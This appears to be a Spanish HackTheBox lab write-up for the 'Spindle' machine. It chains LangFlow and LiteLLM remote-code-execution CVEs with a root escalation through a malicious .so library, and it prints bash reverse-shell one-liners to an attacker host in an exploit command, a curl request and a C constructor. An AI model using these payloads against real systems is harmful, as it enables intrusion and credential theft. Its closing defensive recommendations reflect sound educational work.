---
tags:
  - HackTheBox
  - linux
  - facil
Dificultad: Facil
Os: Linux
---

# Spindle (HackTheBox) — Máquina Linux (Fácil)

## 1. Reconocimiento

### 1.1 Escaneo de puertos con Nmap

```bash
sudo nmap -sS -T4 -p- --min-rate 1000 IP_VICTIMA -oG Puertos -v
```

Salida:

```
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http
```

Solo hay dos puertos abiertos: un servicio SSH y un servicio HTTP. Procedemos a identificar las versiones de ambos servicios:

```bash
sudo nmap -sCV -p 22,80 -n -Pn IP_VICTIMA -oN Targets -v
```

Salida:

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 10.2p1 Ubuntu 2ubuntu3.8 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.28.3 (Ubuntu)
|_http-title: Did not follow redirect to http://spindle.htb/
|_http-server-header: nginx/1.28.3 (Ubuntu)
| http-methods:
|_  Supported Methods: GET HEAD POST OPTIONS
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

### 1.2 Configuración del DNS local

El escaneo revela una redirección hacia un dominio local, por lo que lo añadimos a nuestro archivo de hosts:

```bash
sudo nano /etc/hosts
```

Añadimos la siguiente línea al final del archivo:

```
IP_VICTIMA spindle.htb
```

### 1.3 Identificación de la aplicación web

Al acceder a la página, identificamos que se trata de **LangFlow 1.10.0**. Buscamos en Google vulnerabilidades conocidas para esta versión y encontramos varias, de las cuales dos destacan especialmente:

- **CVE-2026-8481**: requiere un usuario autenticado.
- **CVE-2026-9198**: no requiere autenticación.

Dado que buscamos la vía de menor fricción, optamos por explotar **CVE-2026-9198**, que no exige credenciales.

---

## 2. Explotación inicial — CVE-2026-9198 (RCE no autenticado)

### 2.1 ¿Qué es LangFlow?

LangFlow es una plataforma de código abierto construida en Python/FastAPI que permite crear aplicaciones de inteligencia artificial mediante una interfaz gráfica, conectando modelos de lenguaje, bases de datos, agentes y componentes personalizados en Python.

### 2.2 ¿Cómo funciona el exploit?

Este exploit encadena dos endpoints:

1. `auto_login`, que reparte un token de **SUPERUSER** a cualquiera que lo solicite.
2. `validate/code`, que permite ejecutar código como el usuario del servicio LangFlow sin necesidad de credenciales.

La vulnerabilidad afecta a las versiones 1.0.0 – 1.10.0 y está parcheada en la versión 1.10.1.

Primero se obtiene un token SUPERUSER mediante:

```
GET /api/v1/auto_login
```

LangFlow tiene la variable `LANGFLOW_AUTO_LOGIN` habilitada de forma predeterminada. Cuando está activa, el endpoint `auto_login` emite un JWT de **SUPERUSER** de larga duración a cualquier petición sin credenciales. Combinando esto con el mecanismo que usa LangFlow para ejecutar código dinámicamente mediante `exec`, en lugar de analizarlo de forma segura, se logra ejecución de código remoto. La función vulnerable, ubicada en `src/backend/base/langflow/api/v1/validate.py`, es la siguiente:

```python
for node in tree.body:
    if isinstance(node, ast.FunctionDef):
        code_obj = compile(ast.Module(body=[node], type_ignores=[]), "<string>", "exec")
        try:
            exec(code_obj)                                # <-- ejecuta la función definida
        except Exception as e:
            errors["function"]["errors"].append(str(e))   # <-- el resultado se filtra aquí
```

### 2.3 Referencias

- [NVD — CVE-2026-9198](https://nvd.nist.gov/vuln/detail/cve-2026-9198)
- [IBM Support — aviso relacionado](https://www.ibm.com/support/pages/node/7278927)
- PoC por [joaovicdev](https://github.com/joaovicdev/EXPLOIT-CVE-2026-9198)



### 2.4 Explotación

Clonamos el PoC en nuestra carpeta de trabajo:

```bash
git clone https://github.com/joaovicdev/EXPLOIT-CVE-2026-9198.git
```

Antes de ejecutar el exploit, abrimos un puerto en escucha:

```bash
nc -lvnp 4444
```

Ejecutamos el exploit:

```bash
python3 exploit.py --url http://spindle.htb --cmd "bash -c 'bash -i >& /dev/tcp/IP_ATACANTE/4444 0>&1'"
```

Resultado:

```
[*] target: http://spindle.htb
[*] step 1: requesting SUPERUSER token from /api/v1/auto_login
[+] got SUPERUSER token: eyJhbGciOiJIUzI1NiIsInR5...
[*] step 2: reaching RCE through /api/v1/validate/code
[*] executing command via validate/code: "bash -c 'bash -i >& /dev/tcp/IP_ATACANTE/4444 0>&1'"
```

Y obtenemos nuestra reverse shell:

```
user@952f7dc9f296:/app$ id
uid=1000(user) gid=0(root) groups=0(root)
```

### 2.5 Enumeración del contenedor

Somos el usuario `user`, con permisos limitados. Por las características del prompt (`user@952f7dc9f296`) y el resultado de `hostname` (`952f7dc9f296`), deducimos que estamos dentro de un contenedor Docker.

Probamos a listar las variables de entorno:

```bash
env | sort
```

Salida:

```
DO_NOT_TRACK=true
HOME=/app/data
HOSTNAME=952f7dc9f296
LANGFLOW_AUTO_LOGIN=true
LANGFLOW_DO_NOT_TRACK=true
LANGFLOW_HOST=0.0.0.0
LANGFLOW_LOG_LEVEL=info
LANGFLOW_PORT=7860
LANGFLOW_SKIP_AUTH_AUTO_LOGIN=true
LC_CTYPE=C.UTF-8
OLDPWD=/
OPENAI_API_BASE=http://172.17.0.1:4000/v1
OPENAI_API_KEY=sk-f************************************2
PATH=/app/.venv/bin:/usr/local/bin:/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
PWD=/proc
PYTHON_SHA256=7e32597b99e5d9a39abed35de4693fa169df3e5850d4c334337ffd6a19a36db6
PYTHON_VERSION=3.14.5
SERVER_SOFTWARE=gunicorn/26.0.0
SHLVL=2
USER_AGENT=langflow
_=/usr/bin/env
```

Obtenemos dos datos relevantes: el endpoint de una API en `http://172.17.0.1:4000/v1` y su clave asociada `OPENAI_API_KEY`. Hacemos una verificación con `curl` desde la terminal del contenedor:

```bash
curl -s http://172.17.0.1:4000 | head
```

Salida:

```html
<!DOCTYPE html>
    <html>
    <head>
    <link type="text/css" rel="stylesheet" href="/swagger/swagger-ui.css">
    <link rel="shortcut icon" href="/swagger/favicon.png">
    <title>LiteLLM API - Swagger UI</title>
    </head>
    <body>
    <div id="swagger-ui">
```

Identificamos que se trata de una **API de LiteLLM**. Revisando su documentación de endpoints, encontramos `/v1/models` para administrar modelos:

```bash
curl -s http://172.17.0.1:4000/v1/models \
  -H "Authorization: Bearer sk-f***********************************2"
```

Salida:

```json
{"data":[{"id":"internal-knowledge","object":"model","created":1677610602,"owned_by":"openai"}],"object":"list"}
```

¡Bingo!

---

## 3. CVE-2026-42271 — RCE autenticado vía MCP

Esta vulnerabilidad permite la ejecución de comandos (autenticados) a través de los endpoints de prueba MCP *stdio*, mediante peticiones `POST` a:

- `/mcp-rest/test/connection`
- `/mcp-rest/test/tools/list`

### 3.1 Referencias

- [CVE.org — CVE-2026-42271](https://www.cve.org/CVERecord?id=CVE-2026-42271)

### 3.2 Explotación

Ejecutamos esta vulnerabilidad desde la shell obtenida en el contenedor. Primero abrimos un puerto en escucha en nuestra Kali:

```bash
nc -lvnp 444
```

Luego, desde la shell del contenedor:

```bash
curl -s -X POST http://172.17.0.1:4000/mcp-rest/test/connection \
  -H "Authorization: Bearer sk-f***********************************2" \
  -H "Content-Type: application/json" \
  -d '{
    "transport": "stdio",
    "command": "bash",
    "args": ["-c", "bash -i >& /dev/tcp/IP_ATACANTE/444 0>&1"]
  }'
```

> [!tip]
> Verifica que el puerto no esté ya en uso por la shell anterior.

Obtenemos nuestra nueva shell:

```
litellm: uid=1001(litellm) gid=1001(litellm) groups=1001(litellm)
```

Ya fuera del contenedor, buscamos la *user flag*:

```bash
cat /home/litellm/user.txt
```

**¡User flag obtenida!**

---

## 4. Escalada de privilegios

Buscamos binarios con el bit SUID activado:

```bash
find / -perm -4000 2>/dev/null
```

Entre los resultados, llama la atención que la mayoría de los archivos con este permiso se alojan en `/opt/spindle/`. Al explorar este directorio encontramos una carpeta llamada `model-loader`.

Dentro de `model-loader` hay un script `load-model.sh` que, según observamos con `cat`, lee `manifest.json` y después ejecuta `load_model.py`. Tanto la carpeta `model-loader` como el propio `load-model.sh` tienen permisos de root.

Al revisar los permisos de `manifest.json` con `ls -lah`, descubrimos que, a pesar de lo anterior, nosotros sí tenemos permisos de escritura sobre ese archivo. Al leerlo, identificamos que el campo `custom_ops` admite un archivo `.so` como parámetro. Esto nos da la vía de ataque: inyectar una biblioteca maliciosa `.so` en ese campo, lo que activará el mecanismo de recarga y hará que el servicio (ejecutado como root) la cargue y ejecute.


### 4.1 Compilación de la biblioteca maliciosa (.so)

Creamos el código fuente en C:

```bash
cat > /tmp/x.c << 'EOF'
#include <stdlib.h>
__attribute__((constructor)) static void init(void) {
    system("bash -c 'bash -i >& /dev/tcp/IP_ATACANTE/4445 0>&1'");
}
EOF
```

> [!tip]
> Verifica que el puerto no esté ocupado por otras shells activas.

Compilamos el `.so`:

```bash
gcc -shared -fPIC -o /var/lib/spindle/models/current/x.so /tmp/x.c
```

> [!note] Explicación del comando
> Este comando compila un archivo fuente en C y lo convierte en una biblioteca compartida:
> - `gcc`: invoca el compilador de C.
> - `-shared`: indica que, en lugar de generar un ejecutable normal, se produzca una biblioteca compartida (el `.so`). Este archivo puede ser cargado dinámicamente por otros programas en tiempo de ejecución, que es justo lo que buscamos.
> - `-fPIC` ("Position Independent Code"): prácticamente obligatorio al compilar bibliotecas compartidas, porque estas se cargan en direcciones de memoria que varían según el proceso que las use. Genera código que funciona sin importar en qué dirección de memoria termine cargado.
> - `-o RUTA`: especifica el nombre y la ruta del archivo de salida.

### 4.2 Modificación de manifest.json

Nos ubicamos en el directorio correspondiente:

```bash
cd /var/lib/spindle/models/current
```

Y modificamos el manifiesto para que apunte a nuestra biblioteca maliciosa:

```bash
python3 -c '
import json
path = "manifest.json"
with open(path) as f:
    m = json.load(f)
m["custom_ops"] = ["x.so"]
with open(path, "w") as f:
    json.dump(m, f, indent=2)
'
```

Esto modifica `manifest.json` y solo queda esperar la conexión entrante. Al activarse la recarga del modelo, obtenemos la shell como root.

Verificamos la flag final:

```bash
cat /root/root.txt
```

**¡Root flag obtenida!**

---

## 5. Resumen de la cadena de explotación

1. RCE no autenticado en LangFlow (`CVE-2026-9198`) → shell como usuario dentro de un contenedor Docker.
2. Credenciales de LiteLLM expuestas en variables de entorno del contenedor.
3. RCE autenticado en LiteLLM vía MCP (`CVE-2026-42271`) → shell como `litellm` en el host.
4. Escritura sobre `manifest.json` con permisos insuficientemente restringidos → carga de biblioteca `.so` maliciosa → ejecución como root.

---

## 6. Aprendizajes y recomendaciones defensivas

> Esta sección resume lecciones generales que se desprenden de la cadena de ataque documentada arriba; no añade hallazgos nuevos ni pasos adicionales de explotación.

- **No exponer auto-login en producción**: `LANGFLOW_AUTO_LOGIN` (y variables equivalentes en otras plataformas) nunca deberían estar activas en entornos accesibles públicamente, ya que permiten obtener tokens privilegiados sin credenciales.
- **Evitar `exec`/`eval` sobre código no confiable**: cualquier endpoint que compile y ejecute código Python arbitrario enviado por el usuario (como `validate/code`) debe ejecutarse en un entorno aislado (sandbox) con privilegios mínimos, o eliminarse si no es estrictamente necesario.
- **Gestión de secretos**: las claves de API no deberían quedar expuestas en variables de entorno accesibles desde un contenedor comprometido. Usar un gestor de secretos (Vault, AWS Secrets Manager, etc.) y rotarlas periódicamente reduce el impacto de una fuga como la vista en este caso.
- **Segmentación de red entre contenedores**: la posibilidad de alcanzar `172.17.0.1:4000` (la API de LiteLLM) desde el contenedor de LangFlow sugiere falta de segmentación de red entre servicios. Aplicar políticas de red (p. ej., reglas de Docker/iptables o una malla de servicios) limitaría el movimiento lateral.
- **Mínimo privilegio en permisos de archivos**: `manifest.json` no debería ser escribible por el usuario que ejecuta el servicio comprometido, ni siquiera cuando el script que lo consume corre como root. Aplicar permisos estrictos (lectura únicamente para el proceso que lo consume, escritura solo para el proceso administrador) habría frenado la escalada de privilegios.
- **Auditoría de binarios SUID**: ejecutar revisiones periódicas con `find / -perm -4000` (o herramientas como `linpeas`) ayuda a detectar binarios con permisos elevados que no deberían tenerlos, o cuyos mecanismos de recarga son vulnerables a manipulación.
- **Actualización de dependencias**: dado que ambas vulnerabilidades explotadas ya están parcheadas en versiones posteriores (LangFlow 1.10.1 según se indica), mantener las plataformas actualizadas sigue siendo una de las mitigaciones más efectivas y de menor costo.

---

